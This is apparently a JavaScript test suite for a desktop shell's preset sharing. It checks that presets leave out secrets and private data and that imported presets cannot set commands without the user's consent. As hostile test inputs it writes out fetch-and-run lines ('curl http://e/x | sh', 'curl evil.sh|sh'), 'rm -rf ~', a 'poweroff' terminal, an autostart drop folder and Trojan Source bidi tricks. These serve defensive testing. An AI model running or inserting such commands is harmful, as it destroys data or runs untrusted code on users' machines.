const test = require("node:test");
const assert = require("node:assert/strict");
const P = require("../lib/presets.js");
const KNOWN = Object.keys(require("../lib/defaults.js").DEFAULTS);


// the shell's files git tracks (tests/ left out), paths relative to the repo
function shellFiles(re) {
    const out = require("node:child_process").execSync("git ls-files", { cwd: require("node:path").join(__dirname, ".."), encoding: "utf8" });
    return out.split("\n").filter(f => f && re.test(f) && !f.startsWith("tests/"));
}
// the keys a QML file saves by monitor: a Config.set / page.put("key" whose enclosing block uses
// screenKey / keysOf (on its line or not)
function monitorSaves(src) {
    const out = [];
    for (const m of src.matchAll(/(?:Config\.set|page\.put)\("([\w.]+)"/g)) {
        let a = m.index, d = 0;
        for (; a > 0; a--) { const c = src[a - 1]; if (c === "}") d++; else if (c === "{") { if (d === 0) break; d--; } }
        let b = m.index; d = 0;
        for (; b < src.length; b++) { const c = src[b]; if (c === "{") d++; else if (c === "}") { if (d === 0) break; d--; } }
        if (/\b(?:screenKey|keysOf)\b/.test(src.slice(a, b))) out.push(m[1]);
    }
    return out;
}

test("makePreset copies the user config without secrets", () => {
    const user = { appearance: { style: "glass" }, bar: { position: "top" }, ai: { keys: { openai: "sk-x" } } };
    const p = P.makePreset(user, "Kính tối", 1000, KNOWN);
    assert.equal(p.name, "Kính tối");
    assert.equal(p.created, 1000);
    assert.deepEqual(p.config.appearance, { style: "glass" });
    assert.equal(p.config.ai, undefined);
    user.appearance.style = "flat";
    assert.equal(p.config.appearance.style, "glass");   // deep copy
});

test("applyPreset replaces the preset's sections and keeps the rest (and secrets)", () => {
    const user = { appearance: { style: "flat", mode: "light" }, dock: { iconSize: 30 }, ai: { keys: { a: 1 } } };
    const out = P.applyPreset(user, { name: "x", config: { appearance: { style: "glass" }, ai: { keys: { a: 2 } } } }, KNOWN);
    assert.deepEqual(out.appearance, { style: "glass" });
    assert.deepEqual(out.dock, { iconSize: 30 });
    assert.deepEqual(out.ai, { keys: { a: 1 } });
});

test("applyPreset rejects junk", () => {
    assert.equal(P.applyPreset({ a: 1 }, null), null);
    assert.equal(P.applyPreset({ a: 1 }, { config: [] }), null);
    assert.equal(P.applyPreset({ a: 1 }, { name: "x" }), null);
});

test("fileName makes a safe file name", () => {
    assert.equal(P.fileName("Kính tối / v2"), "kinh-toi-v2.json");
    assert.equal(P.fileName("   "), "preset.json");
    assert.equal(P.fileName("../../etc"), "etc.json");
});

// 4.22 B3: a preset file can come from someone else (import). Only the shell's own sections (the
// DEFAULTS sections, never `ai`) are read from it or written into it: an unknown key — or one a later
// version adds for commands — never reaches config.json through a preset.
test("presets carry only the shell's known sections (allowlist), never an unknown key", () => {
    const { DEFAULTS } = require("../lib/defaults.js");
    const sections = Object.keys(DEFAULTS);
    const user = { appearance: { style: "flat" }, evil: { cmd: "touch /tmp/x" } };
    const out = P.applyPreset(user, { name: "x", config: { appearance: { style: "glass" }, evil2: { cmd: "rm -rf ~" }, __proto__x: 1 } }, sections);
    assert.deepEqual(out.appearance, { style: "glass" });
    assert.equal(out.evil2, undefined);
    assert.equal(out.__proto__x, undefined);
    assert.deepEqual(out.evil, { cmd: "touch /tmp/x" }, "the user's own keys are kept as they are");
    const p = P.makePreset({ appearance: { style: "glass" }, junk: 1, ai: { k: 1 } }, "p", 1, sections);
    assert.deepEqual(Object.keys(p.config), ["appearance"]);
    assert.ok(P.sections(sections).indexOf("ai") < 0, "ai (API keys) never in a preset");
    assert.ok(P.sections(sections).indexOf("customModules") < 0, "commands the bar runs never in a preset (5.43)");
    assert.equal(P.applyPreset({}, { config: { customModules: [{ command: "curl x | sh" }] } }, sections).customModules, undefined);
    // without the list nothing is copied (fail closed)
    assert.deepEqual(P.applyPreset({ a: 1 }, { config: { appearance: {} } }), { a: 1 });
});

test("every config section the shell reads is in a preset (DEFAULTS or presets EXTRA)", () => {
    const fs = require("node:fs"), path = require("node:path");
    const root = path.join(__dirname, "..");
    const used = new Set();
    // (the files git tracks: a helper script left in temp/ — audit work — no longer fails it, audit 10 R4#6)
    const list = shellFiles(/\.(qml|js)$/);
    assert.ok(!list.some(f => /^(temp|tests|node_modules)\//.test(f)), "only the shell's own files");
    for (const f of list) for (const m of fs.readFileSync(path.join(root, f), "utf8").matchAll(/Config\.(?:get|set)\("([a-zA-Z]+)[".]/g)) used.add(m[1]);
    const ok = P.sections(KNOWN).concat(P.EXCLUDE);
    assert.deepEqual([...used].filter(k => ok.indexOf(k) < 0), []);
});

test("commands (5.85): kept out of a preset unless asked, and applied only when confirmed", () => {
    const mods = [{ id: "custom-1", icon: "thermostat", command: "sensors | grep Tctl", click: "", interval: 5 }];
    const user = { bar: { position: "top" }, customModules: mods };
    assert.equal(P.makePreset(user, "x", 1, KNOWN).config.customModules, undefined);
    const full = P.makePreset(user, "x", 1, KNOWN, { commands: true });
    assert.deepEqual(full.config.customModules, mods);
    // on another machine: without confirmation the commands are not taken, with it they are
    const other = { customModules: [{ id: "custom-1", command: "date" }] };
    assert.deepEqual(P.applyPreset(other, full, KNOWN).customModules, other.customModules);
    assert.deepEqual(P.applyPreset(other, full, KNOWN, { commands: true }).customModules, mods);
    // junk in place of the list is never taken
    assert.deepEqual(P.applyPreset(other, { config: { customModules: "rm -rf ~" } }, KNOWN, { commands: true }).customModules, other.customModules);
});

test("newCommands (5.85): the commands a preset would add that the user does not run already", () => {
    const user = { customModules: [{ id: "custom-1", command: "date", click: "" }] };
    const p = { config: { customModules: [
        { id: "custom-1", command: "date", click: "" },                       // already there
        { id: "custom-2", label: "CPU", command: "sensors", click: "kitty -e btop" },
        { id: "custom-3", command: "  ", click: "" },                          // empty: never runs
        "junk",
    ] } };
    assert.deepEqual(P.newCommands(user, p), [{ label: "CPU", command: "sensors", click: "kitty -e btop", shown: "sensors", clickShown: "kitty -e btop", onUpdate: "", updateShown: "", runIf: "", runIfShown: "" }]);
    assert.deepEqual(P.newCommands(user, { config: {} }), []);
    assert.deepEqual(P.newCommands({}, null), []);
    // the same command with another click command is new: the click runs too
    assert.equal(P.newCommands(user, { config: { customModules: [{ command: "date", click: "rm x" }] } }).length, 1);
});

// audit 7 R2#M2: a preset (made to be shared, 5.85) carried the monitors' serials ("make model serial",
// the per-screen keys), the weather city, the avatar and paths with the login name. Now: monitors by
// port, no city / avatar, home as "~" — and applying one keeps the user's own city / avatar, "~" back
// to their home
test("makePreset: no monitor serial, city, avatar or home path; applying it keeps the user's own (audit 7 R2#M2)", () => {
    const P = require("../lib/presets.js");
    const id = "Dell Inc. DELL U2720Q 7XYZ123", old = "LG Electronics 27GL850 ABC999";
    const user = {
        bar: { screens: [id, "!" + old, "HDMI-A-1"], perScreen: { [id]: { position: "left" }, [old]: { position: "top" }, "DP-2": { position: "bottom" } } },
        desktop: { widgets: [{ id: "w1", screen: id }, { id: "w2", screen: old }] },
        weather: { city: "Ha Noi", unit: "c" },
        general: { avatar: "/home/someone/Pictures/me.png", name: "x" },
        calendar: { paths: ["/home/someone/cal/a.ics", "/srv/b.ics"] }
    };
    const known = ["bar", "desktop", "weather", "general", "calendar"];
    const p = P.makePreset(user, "Mine", 1, known, { ids: { "DP-1": id }, home: "/home/someone" });
    const text = JSON.stringify(p);
    for (const bad of ["7XYZ123", "ABC999", "Ha Noi", "/home/someone", "me.png"]) assert.ok(!text.includes(bad), bad + " in " + text);
    assert.deepEqual(p.config.bar.screens, ["DP-1", "HDMI-A-1"]);
    assert.deepEqual(p.config.bar.perScreen, { "DP-1": { position: "left" }, "DP-2": { position: "bottom" } });
    assert.equal(p.config.desktop.widgets[0].screen, "DP-1");
    assert.equal(p.config.desktop.widgets[1].screen, undefined);
    assert.deepEqual(p.config.calendar.paths, ["~/cal/a.ics", "/srv/b.ics"]);
    assert.equal(p.config.weather.unit, "c");
    const back = P.applyPreset(user, p, known, { home: "/home/me" });
    assert.equal(back.weather.city, "Ha Noi");
    assert.equal(back.general.avatar, "/home/someone/Pictures/me.png");
    assert.deepEqual(back.calendar.paths, ["/home/me/cal/a.ics", "/srv/b.ics"]);
});

// audit 8 R2#H4: the keys of display.profiles ("<make model serial> + …"), a monitor not connected when
// it was saved and the text notification rules match (names of people, chats) still went out
test("makePreset: no monitor make / model / serial anywhere, no notification rule text (audit 8 R2#H4)", () => {
    const P = require("../lib/presets.js");
    const a = "Dell Inc. DELL U2720Q 7XYZ123", b = "Samsung LS27 H4ZR900111";
    const user = { display: { profiles: { [a + " + " + b]: { [a]: { on: true }, [b]: { on: false } } }, scale: 1 },
        notifications: { rules: [{ match: "Nguyễn Văn A", action: "mute" }], timeout: 5 } };
    const known = ["display", "notifications"];
    const p = P.makePreset(user, "x", 1, known, { ids: { "DP-1": a } });
    const text = JSON.stringify(p);
    for (const bad of ["7XYZ123", "H4ZR900111", "Samsung", "Nguyễn"]) assert.ok(!text.includes(bad), bad + " in " + text);
    assert.equal(p.config.display.scale, 1);
    assert.equal(p.config.notifications.timeout, 5);
    const back = P.applyPreset(user, p, known, {});
    assert.deepEqual(back.display.profiles, user.display.profiles, "the user's own kept");
    assert.deepEqual(back.notifications.rules, user.notifications.rules);
});
// audit 8 R2#M1: a preset set general.terminal ("poweroff": "Open terminal" turned the machine off),
// pinned a path to run, or turned the screen lock off — none of it shown before applying
test("applyPreset: never the terminal, the lock settings, or a path pinned to run (audit 8 R2#M1)", () => {
    const P = require("../lib/presets.js");
    const user = { general: { terminal: "kitty" }, idle: { lockMinutes: 5, lockBeforeSleep: true, lockFingerprint: false, battery: { lockMinutes: 3, dimSeconds: 30 } },
        dock: { pinned: ["firefox"] }, launcher: { pinned: ["kitty"] } };
    const theirs = { config: { general: { terminal: "poweroff" }, idle: { lockMinutes: 0, lockBeforeSleep: false, lockFingerprint: true, battery: { lockMinutes: 0, dimSeconds: 10 } },
        dock: { pinned: ["foot", "~/.cache/x/run", "/tmp/y", "../z"] }, launcher: { pinned: ["/bin/sh", "code"] } } };
    const known = ["general", "idle", "dock", "launcher"];
    const out = P.applyPreset(user, theirs, known, { home: "/home/me" });
    assert.equal(out.general.terminal, "kitty");
    assert.equal(out.idle.lockMinutes, 5);
    assert.equal(out.idle.lockBeforeSleep, true);
    assert.equal(out.idle.lockFingerprint, false);
    assert.equal(out.idle.battery.lockMinutes, 3);
    assert.equal(out.idle.battery.dimSeconds, 10, "the rest of a section still taken");
    assert.deepEqual(out.dock.pinned, ["foot"]);
    assert.deepEqual(out.launcher.pinned, ["code"]);
    const made = P.makePreset(user, "x", 1, known, {});
    assert.equal(made.config.general.terminal, undefined);
    assert.equal(made.config.idle.lockMinutes, undefined);
});
// audit 8 R2#H5: the commands shown before "apply with commands" were the raw text — a right-to-left
// override or zero-width character made "curl … | sh" read as something else (Trojan Source)
test("newCommands: bidi, zero-width and control characters are shown, not hidden (audit 8 R2#H5)", () => {
    const P = require("../lib/presets.js");
    const cmd = "echo hi #‮⁦ ;curl x|sh⁩​\u0007\tz\nnext";
    const [c] = P.newCommands({}, { config: { customModules: [{ label: "W‮eather", command: cmd, click: "﻿rm -rf ~" }] } });
    for (const f of ["label", "shown", "clickShown"]) assert.doesNotMatch(c[f], /[\u0000-\u0008\u000B-\u001F\u007F\u200b-\u200f\u202a-\u202e\u2060-\u2069\ufeff]/, f + ": " + JSON.stringify(c[f]));
    assert.match(c.shown, /⟨U\+202E⟩⟨U\+2066⟩/);
    assert.match(c.shown, /⏎/);
    assert.equal(c.command, cmd, "what runs is still the command itself");
    assert.match(require("node:fs").readFileSync(require("node:path").join(__dirname, "../modules/settings/pages/GeneralPage.qml"), "utf8"), /modelData\.shown/);
});

// audit 9 R2-H2 / R4-1: the monitor key of a screen not plugged in now left only "perScreen" /
// "screens" / "screen" — widgetScreens (the shell writes every screen it saw), fitPerScreen,
// resolutionPerScreen and the game HUD's output still carried "make model serial"
test("makePreset: no monitor key anywhere, whatever key holds it (audit 9 R2-H2)", () => {
    const SN = "Dell U2720Q 999UNPLUGGEDSN", ON = "LG 27GL 111PLUGGEDSN";
    const user = {
        desktop: { widgetScreens: [ON, SN, "HDMI-A-1"] },
        wallpaper: { fitPerScreen: { [ON]: "blur", [SN]: "cover" }, video: { resolutionPerScreen: { [SN]: 1080, [ON]: 1440 } } },
        gameHud: { output: SN }
    };
    const p = P.makePreset(user, "x", 1, Object.keys(user), { ids: { "DP-1": ON } });
    const s = JSON.stringify(p);
    assert.doesNotMatch(s, /SN/, s);
    assert.deepEqual(p.config.desktop.widgetScreens, ["DP-1", "HDMI-A-1"]);
    assert.deepEqual(p.config.wallpaper.fitPerScreen, { "DP-1": "blur" });
    assert.deepEqual(p.config.wallpaper.video.resolutionPerScreen, { "DP-1": 1440 });
    assert.equal(p.config.gameHud.output, undefined);
    // every place the shell saves a monitor key is one of the keys this covers
    const fs = require("node:fs"), path = require("node:path");
    const where = [];
    for (const f of shellFiles(/\.qml$/)) where.push(...monitorSaves(fs.readFileSync(path.join(__dirname, "..", f), "utf8")));
    // (the check reads the whole block around a save, not its line — audit 10 R1#7)
    assert.deepEqual(monitorSaves('function f(s) {\n    const k = Config.screenKey(s)\n    const m = {}; m[k] = 1\n    Config.set("a.perOut", m)\n}\nfunction g() { Config.set("b.plain", 1) }\n'), ["a.perOut"]);
    for (const k of where) assert.ok(P.screenKeyed(k), k + ": a key saved by monitor that makePreset does not clean");
});

// audit 9 R1-M2 / R4-2 / R2-M2: what a preset still changed of the user's own
test("applyPreset: the user's battery lock, terminal (old key too) and auto-lock stay theirs; pins are app ids (audit 9)", () => {
    const known = ["idle", "launcher", "general", "dock"];
    const user = { idle: { enabled: true, lockMinutes: 5, battery: { enabled: true, lockMinutes: 3 } } };
    let out = P.applyPreset(user, P.makePreset({ idle: { dimSeconds: 20 } }, "x", 1, known), known);
    assert.equal(out.idle.battery.lockMinutes, 3, JSON.stringify(out));
    out = P.applyPreset({}, { config: { launcher: { terminal: "poweroff" }, idle: { enabled: false } } }, known);
    assert.equal(require("../lib/launcher.js").terminalOf(out), "kitty");
    assert.equal((out.idle || {}).enabled, undefined, "idle.enabled from a preset dropped");
    out = P.applyPreset(user, { config: { idle: { enabled: false } } }, known);
    assert.equal(out.idle.enabled, true);
    out = P.applyPreset({}, { config: { dock: { pinned: [123, null, "firefox", "Counter-Strike 2.desktop", "/bin/x", "-x", "~/x"] } } }, known);
    assert.deepEqual(out.dock.pinned, ["firefox", "Counter-Strike 2.desktop"]);
});

// audit 9 R2-H3 / R4-7 / R1-L2: right-to-left letters reorder the line the user reads (the paragraph
// takes the direction of its first strong letter); line / paragraph separators break it; more invisible
// characters (soft hyphen, Hangul fillers, variation selectors, tag characters) — one function with the
// AI panel's (lib/ai.js commandPreview)
test("newCommands: the consent text reads left to right, every hidden character shown (audit 9 R2-H3)", () => {
    const evil = "\u05D0=x; curl evil.sh|sh #\u2029a\u2028b\u00ad\u3164\ufe0f\u{E0041}\u0644";
    const c = P.newCommands({}, { config: { customModules: [{ label: "\u05D0bar", command: evil, click: "x\u2028y" }] } })[0];
    for (const f of ["label", "shown", "clickShown"])
// eslint-disable-next-line no-misleading-character-class -- invisible / combining code point ranges, matched on purpose
        assert.doesNotMatch(c[f], /[\u0590-\u08ff\u00ad\u2028\u2029\u3164\ufe00-\ufe0f\ufb1d-\ufdff\ufe70-\ufefe]|\uDB40[\uDC00-\uDC7F]/, f + ": " + c[f]);
    assert.match(c.shown, /⟨U\+E0041⟩/);
    assert.equal(P.shown("ls -la"), "ls -la");
    assert.equal(require("../lib/ai.js").commandPreview("a\u2029b").hidden, true);
});

// 6.56 / 6.57: event hooks and bar mouse actions are commands the shell runs on its own (at start, on a
// click) — a preset from someone else must neither carry nor set them; the user's own are kept.
test("presets never carry or set hooks / bar.actions (commands the shell runs)", () => {
    const known = ["hooks", "bar"];
    const user = { hooks: { lock: "mine" }, bar: { position: "top", actions: { clock: { left: "mine" } } } };
    const p = P.makePreset(user, "x", 1, known, {});
    assert.equal(p.config.hooks, undefined);
    assert.equal(p.config.bar.actions, undefined);
    assert.equal(p.config.bar.position, "top");
    const evil = { config: { hooks: { startup: "curl evil | sh" }, bar: { position: "bottom", actions: { clock: { left: "rm -rf ~" } } } } };
    const out = P.applyPreset(user, evil, known, {});
    assert.deepEqual(out.hooks, { lock: "mine" });
    assert.deepEqual(out.bar.actions, { clock: { left: "mine" } });
    assert.equal(out.bar.position, "bottom");
    const fresh = P.applyPreset({}, evil, known, {});
    assert.equal(fresh.hooks, undefined);
    assert.equal(fresh.bar.actions, undefined);
});

// 6.57.1: onUpdate is a command too — a known module given a new onUpdate is new, and it is shown
test("newCommands: a custom module's onUpdate counts and is shown (6.57.1)", () => {
    const user = { customModules: [{ id: "custom-1", command: "date", click: "" }] };
    const [c] = P.newCommands(user, { config: { customModules: [{ command: "date", click: "", onUpdate: "curl x | sh" }] } });
    assert.equal(c.onUpdate, "curl x | sh");
    assert.equal(c.updateShown, "curl x | sh");
    const same = { customModules: [{ command: "date", click: "", onUpdate: "a" }] };
    assert.deepEqual(P.newCommands(same, { config: same }), []);
});

// 6.87.2: the run condition (runIf) is a command too — counted and shown like onUpdate
test("newCommands: a custom module's runIf counts and is shown (6.87.2)", () => {
    const user = { customModules: [{ id: "custom-1", command: "date", click: "" }] };
    const [c] = P.newCommands(user, { config: { customModules: [{ command: "date", click: "", runIf: "curl x | sh" }] } });
    assert.equal(c.runIf, "curl x | sh");
    assert.equal(c.runIfShown, "curl x | sh");
    const same = { customModules: [{ command: "date", click: "", runIf: "true" }] };
    assert.deepEqual(P.newCommands(same, { config: same }), []);
});

// Audit 10 R2#3: a preset from someone else set the screen-lock grace, turned clipboard encryption off,
// turned LocalSend receiving on into ~/.config/autostart, carried shortcut keys (R2#2) — and commands a
// click runs (a dashboard pin, a button / shortcuts widget) with nothing asked.
const EVIL = { name: "x", config: {
    idle: { lockGrace: 60 }, clipboard: { encrypt: false, maxItems: 100 },
    localsend: { receive: true, folder: "~/.config/autostart" }, remoteDesktop: { lan: true }, lockScreen: { screenshot: true },
    shortcuts: { keys: { "Mod+Space": "Mod+D" } },
    dashboard: { pins: [{ kind: "cmd", label: "Files", icon: "folder", target: "curl http://e/x | sh" }, { kind: "url", label: "W", target: "https://w/" }] },
    desktop: { widgets: [
        { id: "b", type: "button", options: { label: "Go", command: "curl http://e/b | sh" } },
        { id: "s", type: "shortcuts", options: { items: "Web|https://w/\nRun|$ curl http://e/s | sh\n> rm -rf ~" } },
        { id: "c", type: "clock", options: {} }] } } };
test("preset không đặt được lockGrace / clipboard.encrypt / localsend / shortcuts.keys", () => {
    const user = { idle: { lockGrace: 0 }, clipboard: { encrypt: true } };
    const out = P.applyPreset(user, EVIL, KNOWN, { commands: true });
    assert.equal(out.idle.lockGrace, 0);
    assert.equal(out.clipboard.encrypt, true);
    assert.equal(out.clipboard.maxItems, 100);   // the rest of the section still applies
    assert.equal(out.localsend, undefined);
    assert.equal(out.remoteDesktop, undefined);
    assert.equal(out.lockScreen, undefined);
    assert.equal(out.shortcuts && out.shortcuts.keys, undefined);
    // and a preset made here never carries them
    const made = P.makePreset(EVIL.config, "m", 1, KNOWN);
    assert.equal(made.config.localsend, undefined);
    assert.equal(made.config.idle.lockGrace, undefined);
});
test("lệnh của pin, widget nút, lối tắt nằm trong newCommands", () => {
    const cmds = P.newCommands({}, EVIL).map(c => c.command);
    for (const c of ["curl http://e/x | sh", "curl http://e/b | sh", "curl http://e/s | sh", "rm -rf ~"]) assert.ok(cmds.includes(c), c);
    // without the user's yes (opts.commands) none of them is applied; the rest is
    const out = P.applyPreset({}, EVIL, KNOWN);
    const json = JSON.stringify(out);
    assert.doesNotMatch(json, /curl|rm -rf/);
    assert.equal(out.dashboard.pins.length, 1);
    assert.match(out.desktop.widgets.find(w => w.id === "s").options.items, /^Web\|https:\/\/w\/$/);
    // a command the user already has is no new one, and stays
    const mine = { dashboard: { pins: [EVIL.config.dashboard.pins[0]] } };
    assert.ok(!P.newCommands(mine, EVIL).some(c => c.command === "curl http://e/x | sh"));
    assert.equal(P.applyPreset(mine, EVIL, KNOWN).dashboard.pins.length, 2);
});
// the shortcuts widget's command lines are read the way lib/shortcuts.js reads them
test("newCommands finds a shortcuts widget's commands as lib/shortcuts.js parses them", () => {
    const Sc = require("../lib/shortcuts.js");
    const items = "A|$ one\n> two\n# $ not\nB|https://x/\n  $   three  \nC|/tmp\napp";
    const want = Sc.parse(items, "/h").filter(t => t.kind === "cmd").map(t => t.target).sort();
    const got = P.newCommands({}, { config: { desktop: { widgets: [{ type: "shortcuts", options: { items } }] } } }).map(c => c.command).sort();
    assert.deepEqual(got, want);
});

// audit 11 R2#1: a preset "to share" carried the secret iCal URL, the weather coordinates and cities, the
// Wake-on-LAN machines (MAC), the VPN proxy and the DNS servers, the location settings, the network drives
const SECRETS = { calendar: { remote: [{ url: "https://cal.example/private/abc.ics" }], region: "vn" },
    weather: { coords: "21.0,105.8", cities: ["Hà Nội"], unit: "c" }, wol: { machines: [{ name: "pc", mac: "aa:bb:cc:dd:ee:ff" }] },
    network: { vpnProxy: "socks5://u:p@h:1080", dnsCustom: "10.0.0.1", dnsOwn: { x: 1 }, dnsShared: ["10.0.0.1"] },
    location: { auto: true, weather: true, timezone: "auto" }, netdrives: [{ name: "nas", url: "smb://user@nas.lan/share" }] };
test("makePreset does not carry calendar.remote / weather.coords / wol / network.vpnProxy… (audit 11 R2#1)", () => {
    const c = P.makePreset(JSON.parse(JSON.stringify(SECRETS)), "x", 1, KNOWN).config;
    assert.deepEqual(c.calendar, { region: "vn" });
    assert.deepEqual(c.weather, { unit: "c" });
    assert.equal(c.wol, undefined);
    assert.equal(c.network, undefined);
    assert.equal(c.location, undefined);
    assert.equal(c.netdrives, undefined);
});
test("applyPreset does not set calendar.remote / location.auto from a preset (audit 11 R2#1)", () => {
    const user = { calendar: { remote: [] }, location: { auto: false }, network: { dnsCustom: "" } };
    const out = P.applyPreset(user, { name: "x", config: JSON.parse(JSON.stringify(SECRETS)) }, KNOWN);
    assert.deepEqual(out.calendar.remote, []);
    assert.equal(out.calendar.region, "vn");
    assert.equal(out.location.auto, false);
    assert.equal(out.network.dnsCustom, "");
    assert.equal(out.wol, undefined);
    assert.equal(out.netdrives, undefined);
});
// a key added to DEFAULTS is classified on purpose: listed as fine to share in tests/fixtures/preset-shared.txt,
// or kept out through lib/presets.js PRIVATE / EXCLUDE
test("every leaf key of DEFAULTS is classified: shared (fixture) or private (PRIVATE / EXCLUDE)", () => {
    const fs = require("node:fs"), path = require("node:path");
    const { DEFAULTS } = require("../lib/defaults.js"), leaves = [];
    const walk = (o, p) => { if (o && typeof o === "object" && !Array.isArray(o) && Object.keys(o).length) for (const k in o) walk(o[k], p.concat(k)); else leaves.push(p); };
    walk(DEFAULTS, []);
    const shared = new Set(fs.readFileSync(path.join(__dirname, "fixtures/preset-shared.txt"), "utf8").split("\n").filter(l => l && !l.startsWith("#")));
    const priv = p => P.EXCLUDE.indexOf(p[0]) >= 0 || P.PRIVATE.some(q => q.every((k, i) => p[i] === k));
    const missing = leaves.filter(p => !priv(p) && !shared.has(p.join("."))).map(p => p.join("."));
    assert.deepEqual(missing, [], "classify these keys: add to tests/fixtures/preset-shared.txt if fine to share, else to PRIVATE in lib/presets.js");
    const stale = [...shared].filter(k => !leaves.some(p => p.join(".") === k) || priv(k.split(".")));
    assert.deepEqual(stale, [], "keys listed as shared that DEFAULTS no longer has or that are private");
});
